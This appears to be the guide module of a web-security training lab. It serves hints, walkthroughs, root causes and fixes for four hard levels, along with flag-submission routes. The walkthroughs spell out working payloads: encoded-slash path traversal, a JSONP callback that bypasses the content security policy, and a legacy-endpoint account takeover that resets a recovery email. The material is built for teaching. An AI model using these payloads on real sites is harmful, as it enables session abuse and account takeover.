import { json, api, asset } from './http.js';
import { trackHint, trackWalkthrough, trackSolved, progressOf } from './tracker.js';
import { FLAGS } from './flags.js';
import { LEDGER_GUIDES } from './ledger/guides.js';

// Guide text is plain text. Backtick spans mark inline code; the widget renders
// them as <code> elements with textContent, never as HTML.
export const LEVEL_GUIDES = {
  ...LEDGER_GUIDES,

  hard1: {
    title: 'H1 · Layered path checks',
    objective: 'Find one document name that passes both the client and the server prefix checks and still reads `/api/internal/hard-secret`.',
    hints: [
      'Both checks look right in isolation. Compare what each one actually inspects: the parsed client pathname versus the raw request path.',
      'The client check runs on the URL parser\'s `pathname`, where encoded slashes are still text. The server decodes percent escapes after its raw-prefix gate, then normalizes dot segments.',
      'Encode the slashes, not the dots.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice`.',
        'Enter `..%2finternal%2fhard-secret`. The client pathname is `/api/docs-h1/..%2finternal%2fhard-secret`, which starts with `/api/docs-h1/`, so the client check passes.',
        'The raw request path also starts with `/api/docs-h1/`, so the server gate passes. The server then decodes to `/api/docs-h1/../internal/hard-secret` and routes to `/api/internal/hard-secret`.',
      ],
      payload: '..%2finternal%2fhard-secret',
      rootCause: 'The browser does not treat `%2f` as a separator, but the server does after decoding, so both prefix checks inspect a different path than the one routed.',
      fix: 'Decode and normalize once, consistently, then compare canonical paths; reject encoded separators where they have no legitimate use and enforce the allowlist at the app.',
    },
  },

  hard2: {
    title: 'H2 · CSP + script gadget',
    objective: 'Under `script-src \'self\'`, turn the widget loader\'s traversal into script execution that displays the H2 flag.',
    hints: [
      'Inline handlers are blocked by the CSP. Which same-origin URLs return JavaScript? The widget path check has the same encoded-slash weakness as H1.',
      'The legacy endpoint `/api/hard2/jsonp` returns `<cb>({"ok":true});` and does not validate the callback.',
      'Make the callback run your own code and end it with `//` to comment out the trailing call. The flag endpoint `/api/lab/flags/hard2` requires the signed-in session.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice`.',
        'Write the callback: `(async()=>{const f=await (await fetch(\'/api/lab/flags/hard2\')).json();const b=document.getElementById(\'xss-banner\');b.hidden=false;b.textContent=\'Script executed — \'+f.flag;})()//`.',
        'URL-encode the callback as `cb` and prefix it with the traversal `..%2f..%2fapi%2fhard2%2fjsonp?cb=`. The client sees a path under `/api/widgets/`; the server decodes it to `/api/hard2/jsonp`.',
        'The loader adds a `<script>` whose source is same-origin, so the CSP allows it. The JSONP response runs your callback, which fetches the flag with the session and shows it.',
      ],
      payload: "..%2f..%2fapi%2fhard2%2fjsonp?cb=(async()%3D%3E%7Bconst%20f%3Dawait%20(await%20fetch('%2Fapi%2Flab%2Fflags%2Fhard2')).json()%3Bconst%20b%3Ddocument.getElementById('xss-banner')%3Bb.hidden%3Dfalse%3Bb.textContent%3D'Script%20executed%20%E2%80%94%20'%2Bf.flag%3B%7D)()%2F%2F",
      rootCause: 'CSP `\'self\'` trusts every same-origin script, including a JSONP endpoint that reflects an unvalidated callback.',
      fix: 'Serve JSON, not JSONP (or validate callbacks strictly), fix the encoded-slash path check, and do not rely on CSP as the only control.',
    },
  },

  hard3: {
    title: 'H3 · Legacy endpoint ATO',
    objective: 'Change alice\'s recovery contact to `attacker@evil.invalid` without knowing her password, and read the flag from the response.',
    hints: [
      'The modern endpoint `/api/account/recovery-v2` rejects updates without the current password. Is it the only route that changes the recovery contact?',
      'The legacy mobile route `/api/account/recovery-legacy` accepts only the session. Use the same JSONP widget gadget as H2 (`/api/hard3/jsonp`) to run code in this page.',
      'Your callback should POST JSON `{"recoveryEmail":"attacker@evil.invalid"}` to the legacy route and display the response; end it with `//`.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice` and confirm the settings form requires the current password.',
        'Write the callback: `(async()=>{const r=await fetch(\'/api/account/recovery-legacy\',{method:\'POST\',headers:{\'Content-Type\':\'application/json\'},body:JSON.stringify({recoveryEmail:\'attacker@evil.invalid\'})});const d=await r.json();const b=document.getElementById(\'xss-banner\');b.hidden=false;b.textContent=\'Legacy endpoint used → \'+d.recoveryEmail+\' — \'+d.flag;})()//`.',
        'URL-encode it as `cb` behind `..%2f..%2fapi%2fhard3%2fjsonp?cb=` and load it as a widget. The same-origin script passes the CSP and runs in the signed-in page.',
        'The POST is same-origin with the HttpOnly session cookie and a valid `Origin`, so the legacy route accepts it and returns the flag.',
      ],
      payload: "..%2f..%2fapi%2fhard3%2fjsonp?cb=(async()%3D%3E%7Bconst%20r%3Dawait%20fetch('%2Fapi%2Faccount%2Frecovery-legacy'%2C%7Bmethod%3A'POST'%2Cheaders%3A%7B'Content-Type'%3A'application%2Fjson'%7D%2Cbody%3AJSON.stringify(%7BrecoveryEmail%3A'attacker%40evil.invalid'%7D)%7D)%3Bconst%20d%3Dawait%20r.json()%3Bconst%20b%3Ddocument.getElementById('xss-banner')%3Bb.hidden%3Dfalse%3Bb.textContent%3D'Legacy%20endpoint%20used%20%E2%86%92%20'%2Bd.recoveryEmail%2B'%20%E2%80%94%20'%2Bd.flag%3B%7D)()%2F%2F",
      rootCause: 'Re-authentication is enforced on the modern API version only; the legacy route predates it. HttpOnly, SameSite and Origin checks do not stop same-origin script.',
      fix: 'Centralize authorization so every API version enforces re-authentication, inventory and retire legacy routes, and remove the JSONP gadget.',
    },
  },

  hard4: {
    title: 'H4 · COOP opener isolation',
    path: '/hard4',
    objective: 'Open a help popup that keeps `window.opener`, so it can read the support token rendered only in this page.',
    gecko: 'Gecko does not see this source: the channel is typed into a form and the sink is `window.open`, not a request the page fetches.',
    hints: [
      'Open the `chat` channel first and read what the popup reports. What header made `window.opener` null?',
      'COOP protects only the response that sends it. The review block lists a legacy help route, `/compat/help`, served without the header.',
      'The client checks that the resolved path starts with `/help/`. Reach `/compat/help` with encoded slashes: `..%2fcompat%2fhelp`.',
    ],
    walkthrough: {
      steps: [
        'Read the setup. This page shows a support token that should never leave it. Help channels open in a popup: the client builds `/help/${channel}`, resolves it with `new URL`, checks the path starts with `/help/`, and calls `window.open(url, \'chainlab-help\', \'popup\')`.',
        'Baseline: enter `chat` and click Open help window. `/help/chat` is served with `Cross-Origin-Opener-Policy: same-origin`, so the browser puts the popup in a new browsing context group and `window.opener` is `null`. The popup says it is isolated, and the token is safe.',
        'Why that matters: a popup that keeps `window.opener` and is same-origin with this page can read and change this page\'s DOM. COOP is the only thing stopping a same-origin help page from doing that, and COOP is set per response.',
        'Recon: the review block shows that `/compat/help`, an older help page, is still deployed without the COOP header. You cannot type `../compat/help`: the browser resolves it to `/compat/help` and the `/help/` prefix check rejects it.',
        'Bypass the check: enter `..%2fcompat%2fhelp`. `new URL` keeps `%2f` inside one path segment, so the resolved path is `/help/..%2fcompat%2fhelp`, which starts with `/help/` and passes.',
        'The server decodes the path once before routing (as in H1), so `/help/../compat/help` normalizes to `/compat/help` and the legacy page is served without COOP.',
        'Impact: the legacy popup keeps `window.opener`. Its script reads `opener.document.getElementById(\'support-token\')` and writes the token and the flag into this page\'s status line. Compare the token with the one shown here.',
        'Takeaway: COOP must be on every route a popup can reach, and popup destinations should be allowlisted rather than built from input.',
      ],
      payload: '..%2fcompat%2fhelp',
      rootCause: 'Isolation depends on every reachable popup route sending COOP, and the popup destination is built from input that the client and server decode differently.',
      fix: 'Open popups with `noopener`, apply COOP to every route a popup can reach, retire legacy pages, and allowlist popup destinations instead of concatenating input.',
    },
  },
};

const TOTAL_HINTS = 3;
const progress = new Map(); // level id -> { hints: 0..3, walkthrough: boolean }

// Levels with a flag complete by submitting it (or by the widget spotting it on
// the page). Defended levels have no flag: you confirm the defense held.
const LEVEL_FLAGS = {
  ...Object.fromEntries(Object.keys(LEDGER_GUIDES).map((id) => [id, FLAGS[id] ?? null])),
  hard1: FLAGS.hard1,
  hard2: FLAGS.hard2,
  hard3: FLAGS.hard3,
  hard4: FLAGS.hard4,
};

function guideState(id) {
  const guide = LEVEL_GUIDES[id];
  const state = progress.get(id) ?? { hints: 0, walkthrough: false };
  const tracked = progressOf(id);
  const solved = tracked.status === 'solved' || tracked.status === 'reviewed';
  return {
    id,
    title: guide.title,
    objective: guide.objective,
    gecko: guide.gecko ?? null,
    hintsUnlocked: state.hints,
    totalHints: TOTAL_HINTS,
    hints: guide.hints.slice(0, state.hints),
    walkthrough: state.walkthrough ? guide.walkthrough : null,
    completion: LEVEL_FLAGS[id] ? 'flag' : 'confirm',
    solved,
    flag: solved ? tracked.flag : null,
  };
}

function update(id, change) {
  const state = progress.get(id) ?? { hints: 0, walkthrough: false };
  progress.set(id, change(state));
}

export const guideRoutes = [
  ['GET /assets/guide.js', asset('guide.js', 'text/javascript')],
  ['POST /api/guide/reset', api((_req, res) => {
    progress.clear();
    res.writeHead(204, { 'Cache-Control': 'no-store' }).end();
  })],
  ...Object.keys(LEVEL_GUIDES).flatMap(id => [
    [`GET /api/guide/${id}`, (_req, res) => json(res, 200, guideState(id))],
    [`POST /api/guide/${id}/hints`, api((req, res) => {
      update(id, state => ({ ...state, hints: Math.min(TOTAL_HINTS, state.hints + 1) }));
      trackHint(req, id, progress.get(id).hints);
      json(res, 200, guideState(id));
    })],
    [`POST /api/guide/${id}/walkthrough`, api((req, res) => {
      update(id, state => ({ ...state, walkthrough: true }));
      trackWalkthrough(req, id);
      json(res, 200, guideState(id));
    })],
    [`POST /api/guide/${id}/submit`, api((req, res, _session, input) => {
      const expected = LEVEL_FLAGS[id];
      const submitted = typeof input.flag === 'string' ? input.flag.trim() : '';
      if (!expected) {
        json(res, 400, { error: 'no_flag_for_level' });
        return;
      }
      const correct = submitted === expected;
      if (correct) trackSolved(req, id, expected);
      json(res, 200, { ...guideState(id), correct, ...(correct ? { solved: true, flag: expected } : {}) });
    }, { body: true })],
    [`POST /api/guide/${id}/complete`, api((req, res) => {
      if (LEVEL_FLAGS[id]) {
        json(res, 400, { error: 'submit_the_flag' });
        return;
      }
      trackSolved(req, id, null);
      json(res, 200, { ...guideState(id), solved: true });
    })],
  ]),
];
